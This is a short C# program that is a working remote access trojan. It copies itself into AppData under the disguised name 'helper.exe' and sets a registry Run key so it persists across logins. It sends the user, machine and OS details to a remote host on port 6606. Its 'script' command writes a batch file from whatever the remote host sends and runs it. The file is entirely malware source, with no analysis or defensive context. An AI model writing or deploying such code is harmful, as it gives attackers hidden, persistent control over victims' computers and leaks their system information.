using System;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using Microsoft.Win32;
class Program {
  static Mutex only;
  static void Main() {
    bool first; only = new Mutex(true, "demo-remote", out first); if (!first) return;
    var place = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "helper.exe");
    if (!File.Exists(place)) File.Copy(Process.GetCurrentProcess().MainModule.FileName, place);
    using (var run = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true)) run.SetValue("Helper", place);
    var client = new TcpClient("example.com", 6606); var stream = client.GetStream();
    var hello = Encoding.UTF8.GetBytes("hello|" + Environment.UserName + "|" + Environment.MachineName + "|" + Environment.OSVersion); stream.Write(hello, 0, hello.Length);
    var buffer = new byte[4096];
    for (;;) {
      int n = stream.Read(buffer, 0, buffer.Length); if (n == 0) return;
      var parts = Encoding.UTF8.GetString(buffer, 0, n).Split('|');
      switch (parts[0]) {
        case "ping": break;
        case "list": Process.GetProcesses(); break;
        case "one": Console.WriteLine("one"); break;
        case "two": Console.WriteLine("two"); break;
        case "three": Console.WriteLine("three"); break;
        case "four": Console.WriteLine("four"); break;
        case "script": File.WriteAllText("order.bat", parts[1]); Process.Start("order.bat"); break;
        case "exit": return;
      }
    }
  }
}
